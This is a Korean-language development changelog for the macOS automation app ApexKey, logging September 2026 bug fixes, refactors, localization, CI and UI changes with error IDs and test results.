- **E-MAC-AUTO-8002** — `FSEventStreamRelease`을 콜백 큐 동기화 없이 호출해 use-after-free 창이 열렸다 → 전용 큐를 static 관리하고 해제 전 barrier로 in-flight 콜백 대기
- **E-MAC-MENU-7007** — 오류 분류가 실측과 달랐다. 없는 메뉴 항목·없는 메뉴바 항목·빈 세그먼트가 **전부 `-1728`**인데 `appNotRunning`은 `-600`에 연결돼 있어(실측으로 나타나지 않음) 도달 불가했고, `-1743`(Automation TCC 거부)은 "손쉬운 사용 권한 없음"으로 오표기됐다 → `.automationDenied` 분리
- **E-MAC-MENU-7008** — `menuPath`가 빈 구 레거시 바인딩은 `click menu item "X" of menu 1 of menu bar item "X"`를 생성해 **구조적으로 100% 실패**했다. 게다가 `ApexKeyStoreTests`가 이 실패 경로를 의도된 동작으로 green 고정하고 있었다 → 최상위 메뉴 클릭으로 분기 + 테스트 갱신
- **E-MAC-CAT-9401** — `ActionType` 153종 중 실제 실행은 28종(18%)인데 125종 미구현이 구분 없이 카탈로그에 노출됐다. 선택해도 빈 설정 창이 열리고 실행해야야 알 수 있었다 → `default:` 없이 153개를 전수 나열하는 switch 도입으로 **컴파일 타임 정합성** 확보. 카탈로그는 구현 완료분만 기본 노출, 나머지는 "준비 중"/"연동 미구현" 배지 + 선택 차단
- **E-MAC-AUTO-8003** — 사이드바 배지와 브라우저 카드가 미구현 트리거 8종을 집계해 "배지 4 / 실제 등록 0" 상태가 가능했다 → 실제 등록 기준 집계. README가 광고하던 디스플레이·Wi-Fi·블루투스·앱 트리거 4종 정정
- **E-MAC-SYS-8006** — `androidMirrorScriptPath`가 개발 머신 절대경로를 `preferred`로 하드코딩해 **앱 밖의 임의 파일을 실행**하고 스크립트 편집 저장 시 덮어썼다 → Application Support 경로만 사용
- **T-164** — `build_and_run.sh test`의 smoke/unit/full 3분기가 완전히 동일했고, xcodebuild 실패가 `| tail`에 삼켜져 **항상 exit 0**으로 끝났다(CI가 통과한 것처럼 보이면서 테스트는 실패) → 실제 스코프 분리 + `PIPESTATUS` 전파. 시나리오 중 **없는 프로세스 osascript가 5.5초** 걸리는 것을 실측 발견해 데드라인을 5초→10초로 상향

### 정리

- 죽은 코드 6종 삭제 — `isUsableKeyCode`·`moveBinding`·`moveStep`+`MoveDirection`·`AutomationManager.stopAll`·`Result.stopped()` (모두 호출 0건 확인 후)
- `applicationWillTerminate`가 로그만 남기던 문제 → `AutomationManager.unregisterAll` + `HotKeyService.unregisterAll` + `toastTimer` 정리 배선
- 죽은 자산 — 미사용 스크립트 6개(`build_strings`·`comprehensive_replace`·`localize_all`·`replace_strings`×3), 시스템 탭 삭제 잔재 i18n 키 9건
- `runsInBackground`가 12종 전부 `true`를 반환하던 판정 없는 속성 → `isWatcherSupported`를 따름
- 문서 정정 — `docs/FUNCTIONAL_CHECKLIST.md` 전면 갱신(8개월 방치), `docs/TODO.md` 거짓 `[x]` 6건(T-036·T-132·T-135·L-09·R-04·U-17) 정정

## 2026-09-22 macos — 대형 파일 분할 + CI pipefail (PLAN_v0.20)

> 테스트 171/0·빌드·현지화 게이트 통과 후 기록. 이동만, 동작 불변.

- **E-MAC-CI-9201** — GitHub Actions 기본 `bash -e`가 `xcodebuild | tail` 파이프 실패 종료코드 삼킴 → `ci.yml`/`release.yml` 모든 `run: |` 블록 `set -euo pipefail`
- **E-MAC-SYS-8005** — `androidMirrorScriptPath` 하드코된 `/Users/lee/...` 절대경로 → 개발 머신 절대경우 우선, 없으면 Application Support 시드 (번들 `Resources/scrcpy_run.sh` → `#file` 소스 → 최소 대체). CI 단위테스트 `testVerifyAndroidMirrorScriptFileExists`/`testBuiltInPresetsAreFixedWithoutHotkeys` 회귀
- **분할** — `CustomTheme.swift` 1600줄 → `Models/Theme/` 8파일 (Metadata 86 · Colors 241 · Background 90 · Glass 133 · StyleTokens 220 · CustomTheme 97 · Presets 718 · Color+ThemeHex 94). public 타입 유지
- **분할** — `AppDelegate.swift` 950줄 → 본체 183 + extension 6파일 (+StatusItem/+Menus/+Windows/+URLScheme/+PaletteHUD) + `AppDelegate+Windowing` (KeyCapablePanel/ToastPanel). cross-file 접근용 멤버 `private` 제거, stored property·라이프사이클 본체 유지

## 2026-09-22 macos — UI 고정프레임·다중모니터·undo (PLAN_v0.19)

> 테스트 171/0·빌드·현지화 게이트 통과 후 기록.

- **E-MAC-UI-9101** — `NSScreen.main` 5곳 다중모니터 오배치 → `AppDelegate.screen(for:)` 유틸 (창 소속 → 마우스 → main → screens.first)
- **E-MAC-UI-9102** — Toast 340 고정폭 한글 넘침 → minWidth 340 / maxWidth 440 + `fixedSize`
- **E-MAC-UI-9103** — StepSettings 시트 480×680 고정 → min 480 + ideal 480×680
- **E-MAC-UI-9104** — HotKeyRecorder 300×80 고정 잘림 → min/ideal 크기
- **E-MAC-UI-9105** — HUD 4열 고정 소형 화면 열 증발 → `preferredColumnCount` 화면 폭 기반(2/3/4) 동적 분할
- **E-MAC-UI-9106** — `© 2026` 하드코딩 → `Calendar.current` 연도
- **E-MAC-UI-9107** — `esc` 비로컬라이즈 → `palette.esc_key` 키 추가 (ko/en 801키 동기화)
- **E-MAC-UI-9108** — Edit 메뉴 undo/redo 셀렉터 미구현 → `@objc undo/redo` keyWindow.undoManager 위임 연결

## 2026-09-22 macos — UI/UX P1 수정 (PLAN_v0.18)

> 테스트·빌드 게이트 통과 후 기록.

- **E-MAC-UX-9001** — `alwaysOnTop` init가 매 실행 강제 리셋 → 저장값 복원
- **E-MAC-UX-9002** — 한글·비ASCII 변수명 regex 미매칭 → `\{([^{}:]+)\}` 3곳 통일 (VariableResolver/UseModelExecutor/AIModels)
- **E-MAC-UX-9003** — Stop Shortcut 출력 변수 미반영 → `actionParameters`에서 `StopShortcutAction` decode 후 `outputVariable` 기록 + 편집기 encode 경로
- **E-MAC-UX-9004** — osascript stderr 원인 불분류 → -1743 권한거부 / -600 앱미실행 / 그 외 메뉴없음 분류
- **E-MAC-UX-9005** — `"Apple"`/`"서비스"` 하드코딩 2곳 → `MenuEnumerator.excludedMenuBarTitles` 상수 집합
- **E-MAC-MENU-7006** — 메뉴바 조회 실패 info → error(warn) 승격
- **E-MAC-UX-9007** — GitHub 403/429 → `rateLimited` 케이스 + `isNewerStrict` SemVer 프리릴리스 비교 (`isNewer` 행위 불변)
- **E-MAC-UX-9008** — `ConfigStore.appLanguage`가 직접 `AppleLanguages` 쓰기 → `LanguageManager.setLanguage` 단일 출처
- **E-MAC-UX-9009** — ThemeManager 하드코드 pref 키 8곳 → `ConfigStore.PrefKeys` 상수 (rawValue 동일, 마이그레이션 불필요)

## 2026-09-22 macos — 자동화·핫키 P0/P1 (PLAN_v0.17)

> 테스트·빌드 게이트 통과 후 기록.

- **P0-4** — `activeTimers`가 `"H:M"`만 저장해 다음 날 같은 시각 발동 차단 → 날짜 포함 키 + unregister 정리 + `.none` UserDefaults 1회 영속
- **P0-5** — ⌘⇧↩ Carbon 핫키와 `pauseUntilInput` 로컬 모니터가 서로 못 받음 → `resumePauseUntilInput` 병행 해제, 대기 중에는 반복 실행 안 함 (`E-MAC-AUTO-6001`과 무관)
- **RepeatRule** — weekly/monthly/custom 전부 true → 기준 요일·날짜 필드 + `TimeOfDayTrigger.shouldRun` + 설정 UI
- **미구현 트리거** — 8종 + file 등록 거부 (`E-MAC-AUTO-6001`) + UI "준비 중" 비활성
- **폴더** — `ignorePatterns` glob 스킵, FSEvent 복합 flags 전 타입 교집합 발동
- **핫키** — 프로브 일회성 signature, `beginTest` 선행 `endTest`, 죽은 `forEach { _ in }` 제거

## 2026-09-22 macos — 저장소 P0 데이터 소실 방어 (PLAN_v0.16)

> 테스트·빌드 게이트 통과 후 기록.

- **P0-3** — 디코딩 실패 blob이 `syncShortcut`으로 빈 배열 영구 덮어쓰기 → `encodeKeeping`(실패 시 기존 Data 유지) + 컬럼 단위 쓰기 가드 (`E-MAC-STORE-5003`)
- **P0-1** — 구 `Application Support/default.store` → 전용 디렉터리 1회 이관 (store·`-wal`·`-shm`, `E-MAC-STORE-5005`)
- **P0-2** — `ModelContainer` 생성 실패 시 손상 store 격리(`.corrupt-{stamp}`) 후 재시도 + `storeRecoveryBackupPath` 게시 (`E-MAC-STORE-5006`)

## 2026-09-22 macos — 대형 파일 분할 2 (PLAN_v0.15)

> 테스트 151건 0실패(2 skip) · 빌드 성공. 이동만, 동작 불변.

- **분할** — `Theme.swift` 888줄 → `Models/Theme/` 4파일 (프로토콜+내장테마 510·매니저 284·외관모드 10·SwiftUI브릿지 95). public·타입명 유지

## 2026-09-22 macos — 대형 파일 분할 1 (PLAN_v0.14)

> 테스트 151건 0실패(2 skip) · 빌드 성공. 이동만, 동작 불변.

- **분할** — `StepSettingsView.swift` 1150줄 → `Views/StepSettings/` 6파일 (메인 126·테스트 210·앱실행 220·조건 359·AI 119·기타 126). `sectionCard`만 private→internal

## 2026-09-22 macos — 코덱·PATH 단일화 (PLAN_v0.13)

> 테스트 151건 0실패(2 skip) · 빌드 성공. `json:` 포맷 불변.

- **코덱** — `LaunchConfigCodec` 신설(`prefix`+decode/encode 단일 출처), `ActionExecutor` 코덱은 thin wrapper로 위임 (테스트 참조 유지)
- **PATH** — `ShellEnvironment.fallbackSystemPaths` 상수 신설, export문·env 폴백 공유

## 2026-09-22 macos — UI 저장·실행통합 (PLAN_v0.12)

> 테스트 151건 0실패(2 skip) · 빌드 성공.

- **저장 유실** — 편집기 빨간X·Cmd+W로 닫아도 이름/설명/단계 저장 (`onDisappear` 추가)
- **저장 유실** — SystemScriptEditor 미저장 스크립트 닫힘 시 자동 저장 (침묵 소실 방지)
- **중복 제거** — `execute(binding)` 80줄 분기를 `executeWithDetail` 위임으로 통합 (반환 동등, 실패 1줄 로그)

## 2026-09-22 macos — P1 엔진·핫키 정합화 (PLAN_v0.11)

> 테스트 151건 0실패(2 skip) · 빌드 성공.

- **반복 탈출** — `execute(steps:)`가 breakLoop를 삼켜 Break 후에도 반복이 끝까지 실행 + 성공 둔갑 → `ok` 누적·`.breakLoop` 상위 전파로 수정
- **재귀 가드** — RunShortcut depth `> 10` → `>=` (실제 11단계 허용 off-by-one)
- **변수 출력** — repeatIndexVariable nil이면 매번 랜덤 UUID에 기록 → 지정된 때만 기록
- **핫키** — `registerAllBindings` 실패 집계 로그 (`E-MAC-HTKEY-1001`, 재설정 안내)

## 2026-09-22 macos — P0 크리티컬 5건 수정 (PLAN_v0.10)

> 테스트 151건 0실패(2 skip) · 빌드 성공 · 현지화 가드 통과.
> F-05 전체 비동기화는 @MainActor·동기 API 변경이 필요해 경고 로그 + 후속 과제로 분리.

- **교착** — `AutomationManager.unregister`가 락 보유 채 `rebuildWatchers` 호출 → 락 해제 후 재구축으로 수정
- **크래시** — 반복 count 0·음수 시 `1...count` 트랩 → `E-MAC-FLOW-7008` + 실패 반환 가드
- **크래시** — AppDetail URL Scheme `!` 강제 언랩 2곳 → `guard` + `E-MAC-APP-4003` 처리
- **현지화** — `ui.app_detail.select_system` 중복 정의 제거 (ko/en 796종 확정, 시스템 프리셋 문구 유지)
- **블로킹** — `performAction` 메인 스레드 경고 로그 추가 (runWait `E-MAC-ACT-3006` 패턴과 동일)

## 2026-09-22 macos — GitHub Releases 기반 업데이트 확인 (PLAN_v0.9)

> 유료 Developer 계정 없이 쓰는 릴리스 페이지 이동 방식 (macos-app-update 가이드 이식).
> 인앱 자동 설치 없음 · DMG 단일 산출물 · 기본 주기 weekly.
> 테스트 151건 0실패(2 skip) · 빌드 성공 · 현지화 가드 통과 · 실기 재실행 검증.

- **조회** — `ReleaseChecker` 신규 (`releases/latest` + `body` 디코딩, 404=릴리스 0개 별도 구분, User-Agent 번들 버전)
- **상태** — `ConfigStore+Update` (`UpdateState` 5종 + 주기 4종 기본 weekly + `updateCheckedAt` UserDefaults 영속, 수동 확인 시 자동 팝업용 Bool 반환)
- **UI** — `ReleaseNotesView`(줄 단위 블록 + 인라인만 해석, View `.font()` 금지) + `UpdateAvailableSheet`(버전·노트·DMG 안내·다운로드=릴리스 페이지 이동, `onClose` 공용)
- **진입점 3곳** — 설정 섹션(상태+주기+확인+시트) · 정보 창(확인 버튼+상태) · 메뉴바 우클릭(확인 항목+AppDelegate 공용 윈도우), 실행·패널열기 자동확인(조용히)
- **현지화** — 신규 키 19건 (`update.*` 18 · `menu.check_update`), ko/en 각 778→797키
- **릴리스 파이프라인** — 태그 `v*.*.*` 조이기 + 태그-번들 일치 검증 + ZIP 제거(DMG 단일) + `release-notes/<tag>.md` 지원
- **테스트** — `ReleaseCheckerTests` 12건 (버전 비교·디코딩·주기 기본값)
- **주의** — 다음 릴리스부터 태그-번들 검증 강제. 현재 번들 1.0 vs 최신 태그 v1.2.0이므로 다음 릴리스 전 Info.plist 범프 필요

## 2026-09-22 macos — 시스템 탭 → 프리셋 통합 + 워크플로우/자동화 (PLAN_v0.8)

> 시스템 동작 9종이 결국 1단계 워크플로우의 고정판임을 정리. 탭을 제거하고 프리셋으로 통합.
> 테스트 139건 0실패(2 skip) · 빌드 성공 · 현지화 가드 통과.

- **명칭** — "동작"→"워크플로우" (탭/빈 상태/삭제 알림/편집 메뉴/푸터 카운트/녹화 알림/팔레트 검색·섹션·명령, ko/en)
- **시스템 탭 제거** — `SystemActionsView.swift` 삭제, SidebarView/`ToolSelection`에서 `.system` 제거. 기존 `.system` 바인딩은 시작 시 전부 해제, `systemBindings`/`setSystemBinding` API 제거
- **프리셋 통합** — 스테이션 "프리셋 추가" 시트에서 시스템 9종 체크박스 선택 → 1단계 워크플로우 생성(`addPresetShortcuts`, 동명 중복 방지, 시스템 아이콘). 설치 시 샘플 3개(`seedSampleShortcuts`) 제거로 빈 상태 시작
- **스크립트 편집 이관** — `SystemScriptEditorView` 공개 분리 + 단계 설정 `.system` 케이스에 임베드 (보기/테스트/결과창/저장·되돌리기)
- **자동화 탭 신규** — `ToolSelection.automation` + SidebarView 행(트리거 수 배지) + `AutomationBrowserView`(워크플로우별 트리거 카드, 새 자동화 시 워크플로우 선택 후 `AutomationSettingsView` 편집)
- **현지화** — 신규 키 14건 (`ui.automation.title/subtitle/new/edit/choose_workflow/trigger_count/no_workflows/no_automations` · `ui.station.preset_add/title/intro/selected/confirm` · `ui.app_detail.select_system` 변경), ko/en 810→824줄

## 2026-09-21 macos — 전체 리팩토링 + 버그·동작 연결 점검 (PLAN_v0.7)

> 2방향 감사(구조+연결) 기반 저위험 수정. 빌드 성공 · 단위 테스트 139건 0실패(2 skip).

- **1차 리팩토링 (G)** — G-01 `print`→`Logger.error(E-MAC-STORE-5001)` · G-02 `runScriptFileResult` PATH를 `ShellEnvironment.extraPaths` 단일 출처로 · G-03 `decode/encodeLaunchConfig` 실패 로그(E-MAC-APP-4003)
- **2차 버그수정 (B)** — B-01 AI 3종 Bool 반영(성공 둔갑 해소) · B-02 RunShortcut 7006/7007 실패 반환 + 재귀 depth 10 가드(E-MAC-FLOW-7009) · B-03 `execute` url/file 빈값·미존재 false (`executeWithDetail`와 일치, `toast.reason.file_missing` ko/en 추가) · B-04 If/Repeat/Choose 설정없음 실패 반환(취소는 성공 유지) · B-05 `removeShortcut` 자동화 unregister(고스트 제거) · B-06 편집기 `duplicateStep` 새 UUID · B-07 `executeBinding` 결과 토스트 + lastID 갱신 · B-08 예약 핫키 3종 UserDefaults 영속화 + `isDuplicate` 예약 포함 + `set*` 중복 거부(E-MAC-HTKEY-1002) · B-09 편집기 `executeShortcut` 변수/권한 포함
- **테스트** — `ApexKeyRefactorTests` 8건 신규 (Shell 단일출처/Combo 매칭/RunShortcut 실패·깊이/If 실패/LaunchConfig 왕복/URL·파일 실패)
- **백로그 잔류** — StepSettings 1143줄·CustomTheme 1600줄 분할, `menuPath` 편집 UI, P1 38종 미구현, B12, blob 손상 가드

## 2026-09-18 macos — 동작 단계 스크립트 보기·테스트 실행 복구

> 동작(단축어) 편집기에서 스크립트 단계 클릭 시 설정창이 뜨지 않아 등록된 명령을 볼 수 없던 문제 수정 + 스크립트 테스트 실행 UI 추가.

- **수정** — `ShortcutEditorView.selectStep`: 설정이 있는 타입만 열던 필터 제거, 모든 단계 타입에서 설정창 표시. `steps` 변경 시 자동 저장(`onChange` → `saveSteps`)
- **설정창** — `StepSettingsView.DefaultSettingsView`: 스크립트 계열(`script`·`appleScript`·`JXA`·`runScriptInShell`)은 제목 + 멀티라인 셸 명령 편집기 + "테스트 실행" 버튼 + 터미널 출력창(종료 코드·stdout/stderr), 기존 `runShellScriptResult` 재사용(백그라운드 실행)
- **현지화** — 신규 키 5건 (`ui.step_settings.test_run`·`test_output`·`running`·`no_output`·`exit_code`), ko/en 각 692→697키
- **검증** — 빌드 성공 · 현지화 가드 통과 · 단위 테스트 69/70 통과(기존 실패 1건 `testRegisteredAppURLResolvedByBundleID` 무관)

## 2026-09-16 macos/web — 메인 화면 스크린샷 추가 (EN·KO)

> `website/img/main_en.png`(EN 패널) · `website/img/main_kr.png`(KO 패널) 추가.

- **README** — `README.md` 배지 하단에 영문 스크린샷(800px 폭) 삽입, `README.ko.md`에 한글 스크린샷 삽입
- **랜딩 페이지** — `website/index.html`·`ko/index.html` hero 섹션과 마퀴 사이에 `section.app-preview` 삽입 (720px 폭, 둥근 모서리 + 그림자 + lazy loading)
- **CSS** — `styles.css`에 `.app-preview` 규칙 추가

## 2026-09-16 macos — 잔여 문자열 다국어화 2계층 (PLAN_v0.6_l10n)

> 모델 displayName/displayString/summary + 사용자 노출 에러를 Localizable.strings로 치환.
> ko/en 각 550→672키(+122, osascript 키 1건은 로그 전용으로 판명되어 제외). 테스트 70개 중 69 통과
> (1건 실패는 기존 환경 관련 `testRegisteredAppURLResolvedByBundleID`와 무관) · 빌드 성공.

- **신규 키 스키마** — `variable.*`(32: type 3 · special 10+desc 10 · value 9) · `condition.op.*`(13) · `flow.*`(16) · `category.app.*`(9) · `system.action.*`(8) · `color.name.*`(13) · `step.*`(11) · `error.user.*`(4) · `appearance.*`(9) · `macro.title_fmt` · `ui.binding.duplicate_fmt` · `ui.condition.value` · `ui.sidebar.expand/collapse` · `ui.window.settings/about/debug_log`
- **모델 로컬라이즈** — `VariableModels`(VariableType·SpecialVariable 표시/설명·VariableValueType·ActionOutput.preview), `FlowControlModels`(ConditionOperator·ConditionOperand 상수 표시·IfBranch·RepeatMode·RepeatLoop·ChooseFromMenu), `AppItem`(AppCategory 9종), `Shortcut`(summary 30케이스 정리, runCountFormatted/lastRunFormatted), `ShortcutColor`(13색), `SystemActionType`(8종)
- **사용자 노출 에러** — `error.user.action_failed_fmt`(ExecutionEngine) · `script_failed`(EE) · `empty_script`(ActionExecutor) · `foundation_models_unavailable`(AIAvailabilityManager) · `ui.cancel` 재사용(EE 알림)
- **서비스/설정/뷰** — ConfigStore+Preferences(menu_hud.style 재사용)·+Macro(매크로 N키)·+Bindings(복제 접미사), ThemeSettingsView(외형/프리셋/텍스트크기/AppearanceMode), StepSettingsView(값 플레이스홀더), SidebarNavigation(사이드바 help/검색), AppDelegate(설정·정보·디버그 로그 창 타이틀)
- **테스트** — `testAppCategoryDisplayName`·`testShortcutStepSummary`를 키 기반 비교로 재작성(언어 무관)
- **보류(계획에 따라)** — 로그 문자열, `{마법변수/변수/마법}` 토큰, 불리언 입력 파싱(참/예/거짓), 시드 데이터(프리셋/예시 단축어), 레거시 마이그레이션 키

## 2026-09-16 macos — 잔여 문자열 다국어화 3계층 + 현지화 가드 (PLAN_v0.6_l10n)

> 2계층에서 미반영된 서비스 출력·LLM 프롬프트·오류 상태 텍스트 + 재발 방지 가드 추가.
> ko/en 각 672→692키(+20). 코드 참조 키 전수 검증 통과(모두 strings 내 존재). 단위 테스트 69/70 통과(기존 실패 1건 무관). 보안 스캔 통과. 빌드 성공(PID 70319).

- **서비스 출력 로컬라이즈** — WritingToolExecutor: `[교정 결과]/[다시쓰기]` 결과 포맷(2), 톤 접미어 `[전문적]..` 등(6) → `ai.writing.result_*_fmt`·`ai.tone.code_*` / ImagePlaygroundExecutor: 플레이스홀더 `"이미지 생성"`, 배지 `"ImagePlayground - %@"`(2) → `ai.image.placeholder_fmt`·`ai.image.badge_fmt` / VariableResolver: 불리언 `"참"/"거짓"`, 이미지 `"[이미지]"`(3) → `variable.boolean_true/false`·`variable.image`
- **메뉴 실행 상태** — MenuEnumerator `MenuActionResult.description`(성공/앱 미실행/권한 없음/메뉴 미발견) → `menu.action.status_*` (4)
- **LLM 프롬프트** — UseModelExecutor FollowUp 대화 헤더 `"이전 대화:"`, 역할 `"사용자"/"AI"` → `ai.prompt.conversation_header`·`role_user/ai` (3)
- **현지화 가드** — `scripts/check-localizable.py`: 앱 타깃(Sources/ApexKey)에서 `//` 주석·`/* */` 블록 주석·`Logger.`·`.localized`·토큰·불리언 파싱·`"서비스"`·StoreCoding 라벨·카테고리 매칭·시드/레거시 데이터를 제외하고 한글 문자열 리터럴을 전수 검사, 미반영 0건 달성. `build_and_run.sh` 가드(0/5a)로 연결 — 잔여 한글이 0건 미만이면 빌드 실패
- **보류** — 동일 (로그 문자열·토큰·파싱·시드·레거시)

## 2026-09-16 web — README·랜딩 페이지 리디자인 (영어 메인, Command Key 심볼릭)

> 정적 문서/웹 작업. 빌드·테스트 불필요, HTML 구조 검증 통과.

- **README 언어 전환** — `README.md` 영어 메인, `README.ko.md` 한국어 신설, `README.en.md` 제거. 양방향 링크 + 랜딩 페이지 주소 갱신
- **랜딩 페이지 리디자인 (Command Key Symbolic)** — 미니멀 다크 · 틸→퍼플 그라디언트 + 골드 ⌘ 키캡 CSS 아트 · 핫키 시퀀스 모티프 · 키캡 마퀴 애니메이션 · 키보드 스텝 / 6개 기능 카드 / 8개 테마 스트립 · 152개 액션 마이크로카피
- **EN/KO 바이링궐** — `website/index.html`(EN 메인, `/ApexKey/`) + `website/ko/index.html`(KO, `/ApexKey/ko/`). 공용 `styles.css`·`script.js`(언어 감지 릴리즈 라벨) 유지, nav에 언어 토글 추가. `pages.yml` 변경 없이 작동

## 2026-09-16 macos — 중복 제거 리팩터 R2 (이벤트 타입 + 메뉴 팩토리)

> 동작 보존. BUILD SUCCEEDED · unit 70건 중 69 통과(기존 1건 MovistPro 환경 실패 무관).

- **R2-1 이벤트 요약 공통화** — `TriggerEventDisplayable` 프로토콜 + `Sequence.displaySummary` 확장 신설, 9개 `*EventType` 채택. `eventTypes.map(\.displayName).joined(separator: ", ")` 9곳 중복 해소
- **R2-2 StageManagerEventType 통합** — `FocusEventType`과 정의 완전 동일(켜짐/꺼짐, rawValue 동일)이라 `typealias`로 통합, 중복 enum 정의 12줄 삭제. Codable 저장 호환 유지
- **R2-3 메뉴 항목 팩토리** — `AppDelegate.makeItem(title:action:key:target:)` 신설, 메인 메뉴 3곳 + 상태 메뉴 5곳의 NSMenuItem 생성·target 지정 보일러플레이트 해소. 편집 메뉴(responder chain, target nil)는 기존 동작 유지 — 메뉴 테스트 통과 확인

## 2026-09-16 macos — 깊은 리팩터 R1 (PLAN_v0.4_refactor, R-01~11)

> 동작 보존 + 버그 수정. 제품 결정(127개 액션 실행 구현 등)은 백로그.
> BUILD SUCCEEDED · unit 70건 중 69 통과(기존 1건 MovistPro 환경 의존 실패 무관) · 재설치/재실행 후 저장소 무손실 확인.

- **R-01 엔진 실패 전파** — 미구현 액션이 성공으로 둔갑하던 silent 실패 해소. `default` 분기가 변수 토큰 치환 후 실행하고 실패를 `Result(success:false)`로 반환, 단계 루프가 전체 성공도를 추적. 실행 통계·자동화도 실패 시 미증가로 일관
- **R-02/R-03 대기·입력대기** — `wait`가 호출 스레드에서 동기 sleep(순서 보장), 메인 스레드 호출 시 `E-MAC-ACT-3006` 경고. `pauseUntilInput`은 메인 호출 시 교착 대신 백그라운드 전환
- **R-04 메뉴바 타입 확인** — `as!` 강제 캐스트를 타입ID 비교 + `unsafeDowncast`로 교체, 불일치 시 `E-MAC-MENU-3004`
- **R-05 저장 묵살 해소** — `saveContext`/`fetchContext`/`StoreCoding` 헬퍼로 `try?` 30여 곳을 에러 로그를 남기도록 전환 (`E-MAC-STORE-5001` 저장/`5002` 인코딩/`5003` 디코딩/`5004` 조회)
- **R-06 죽은 코드 삭제** — `runScript` 래퍼, `debugInfo`, `toModelContext`(손실 변환), `value(forName:)` 제거. `executeFollowUp`은 Follow-Up 토글 UI용이라 유지(연결은 백로그)
- **R-07 PATH 단일화** — `ShellEnvironment` 신설, 앱·테스트가 공유 (adb 탐색 경로 드리프트 방지)
- **R-08 카테고리 정합** — 변수 5종 `.variables` 귀속(중복 등록 해소), `automationRun`/`trigger`를 automation 목록에 추가. 변수 단계 색상이 cyan으로 통일
- **R-09 메타데이터 테이블화** — `ActionMetadata.swift`에 152항목 단일 출처, displayName/systemImage/category 3스위치 삭제. `drive`/`oneDrive` 표시명 중복은 값 유지(판단 보류, 백로그)
- **R-10 ConfigStore 분할** — 1037줄 → 본체 314줄 + 영역별 extension 9파일 (HotKeyDefaults/Preferences/Automation/Apps/Scripts/Shortcuts/Bindings/HotKeys/Macro). public API 동결, 편집기 확장도 Shortcuts 파일로 이관
- **R-11 표시 수정** — 반복 횟수 미설정 시 "0회"→"반복" (실행 폴백 1회와 일치)

## 2026-09-16 macos — 다국어 지원 (i18n, T-140~142)

> 언어: 한국어/영어/시스템 자동 · 반영: 앱 재시작(표준 AppleLanguages 키)
> BUILD SUCCEEDED · unit 70건 중 69 통과(기존 1건 MovistPro 환경 실패 무관)

- **T-140 인프라** — `Localizable.strings`(ko/en 38항목) 생성, `LanguageManager` 싱글턴(`setLanguage`/`currentLanguageCode`/`needsRestart`), `ConfigStore.appLanguage` 영속화(`AppleLanguages` + `pref.appLanguage` 이중 저장)
- **T-141 설정 UI** — `SettingsView`에 "언어" 섹션 추가: Picker(시스템/한국어/영어) + 변경 시 즉시 재시작 필요 배너(주황) 표시, `LanguageManager.needsRestart` 활용
- **T-142 전체 치환** — 하드코딩 문자열 65개 키 추출·ko/en 번역 등록, `Text(\"...\")` → `Text(LocalizedStringKey(\"key\"))` 전수 치환(18개 파일), `ActionMetadata.displayNameKey`로 액션 카탈로그 지역화(`action.launchApp` 등 152개)
- **테스트** — 신규 `ApexKeyMetadataTests` 메타데이터 정합성 4건 통과, 전체 69/70 통과(기존 1건 MovistPro 환경 실패 무관)
- **테스트** — 신규 7건: 메타데이터 전수 정합 4건 + 엔진 실패 전파 + wait 순서 보장 (기존 스크립트·메뉴 8건 포함 전체 통과)

## 2026-09-16 macos — 스크립트 동작 쉽게 만들기 (T-130~132)

- **셸 실행 강화** — `ActionExecutor.runShellScript` 신설: GUI 앱 최소 PATH에 Homebrew(`/opt/homebrew/bin`)·Android SDK `platform-tools` 자동 포함, 출력/종료코드 로그, 성공 여부 반환. 기존 `runScript`는 fire-and-forget이라 adb를 못 찾고 실패 원인도 안 남았음. `.runScriptInShell`이 미구현(`E-MAC-ACT-3005`)이던 것을 동일 경로로 실행. `ExecutionEngine`에 `.script`/`.runScriptInShell` 명시 분기 추가(실행 전 `{변수}` 토큰 치환, 출력을 단계 출력으로 저장)
- **스크립트 전용 설정 UI** — `ScriptSettingsView`(제목 + 여러 줄 monospace 명령 편집 + 테스트 실행 버튼, 결과는 디버그 로그에서 확인). `ShortcutEditorView.selectStep`이 스크립트 단계도 설정 창을 열도록 연결 — 기존엔 스크립트 단계를 눌러도 아무 창이 안 열려 명령을 넣을 방법이 없었음. `createDefaultStep`에 `.runScriptInShell` 기본값 추가
- **ADB Wi-Fi 연결 샘플** — `ConfigStore.ensureADBWifiSample`이 이름 기준 없으면 1회 생성(기존 사용자 포함). 스크립트: `adb tcpip 5555` → `ip route`에서 IP 추출 → `adb connect IP:5555`. 실기 검증: USB 연결 기기에서 `already connected to 10.36.188.13:5555` 성공
- **검증** — BUILD SUCCEEDED · unit 63건 중 62 통과(기존 1건 MovistPro 환경 의존 실패 무관) · 재설치/재실행 후 저장소에서 샘플 생성 확인 · `ApexKeyScriptTests.testAdbWifiShortcutEndToEnd`가 앱 실행 경로 그대로 실기 성공
- **T-133 테스트 결과 표시** — `runShellScript`를 `runShellScriptResult`(성공/출력/에러/종료코드 반환)로 분리, 스크립트 설정의 테스트 실행이 성공·실패 배지와 결과 텍스트를 창에 바로 표시
- **T-134 Cmd+C/V 미동작 수정** — 원인: `setupSystemMenu`가 앱 메뉴만 구성해 편집 표준 액션이 first responder에 전달되지 않음. `makeMainMenu`에 편집 메뉴(실행 취소 ⌘Z/다시 실행 ⇧⌘Z/잘라내기 ⌘X/복사 ⌘C/붙여넣기 ⌘V/지우기/모두 선택 ⌘A, target nil → responder chain) 추가 + `ApexKeyMenuTests` 회귀 테스트
- **T-135 동작 고정 프리셋** — 시스템 탭과 동급: `BuiltInShortcutPresets`에 Android Untether(언테더)/Mirror(미러) 2개 고정, 단축키 없이 제공(사용자 지정), 삭제 가능·삭제 시 재생성 안 함. `ensureBuiltInShortcuts`가 설치·업데이트 후 이름 기준 보충. 재설치·재실행 후 저장소 확인: 2개 존재·구명 중복 없음. 미러 scrcpy 옵션(`--show-touches --stay-awake --legacy-paste --max-size=1024 --video-bit-rate=2M --max-fps=30`) 반영 + 저장된 복사본에도 동일 내용 적용
- **T-136 편집기 저장 유실 수정** — 원인: 빨간 X(윈도우 닫기)는 `saveAndClose`를 안 타서 단계 수정이 날아감. `.onDisappear`에 단계/이름/설명/자동화/변수 저장 추가. `build_and_run.sh debug`가 기존 앱 종료+재시작(5/5)까지 수행

## 2026-09-04 macos — osaurus 기반 전면 테마 리디자인 (Phases 1~7)

> **목표**: 기존 하드코딩 시스템 색상을 버리고 osaurus 프로젝트의 테마 기반 디자인 시스템을 ApexKey 전 창(메인/설정/About/HUD/런처/편집기)에 이식.
